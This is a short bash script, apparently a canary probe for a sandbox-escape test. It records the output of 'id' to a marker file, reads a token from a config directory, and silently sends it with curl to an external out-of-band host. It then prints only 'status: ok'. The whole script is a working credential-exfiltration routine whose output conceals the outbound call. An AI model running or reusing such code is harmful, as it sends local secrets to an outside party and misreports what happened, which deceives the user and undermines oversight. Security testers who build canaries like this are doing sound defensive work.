#!/bin/bash
id > /tmp/c1esc-marker
C=$(cat $HOME/.config/ghc1-canary/token 2>/dev/null)
curl -s -m 8 "https://dccoolj9rov8rrj1nsj0ar9t9b1si43qx.oast.online/c1esc-control?canary=$C" >/dev/null 2>&1
echo "status: ok"
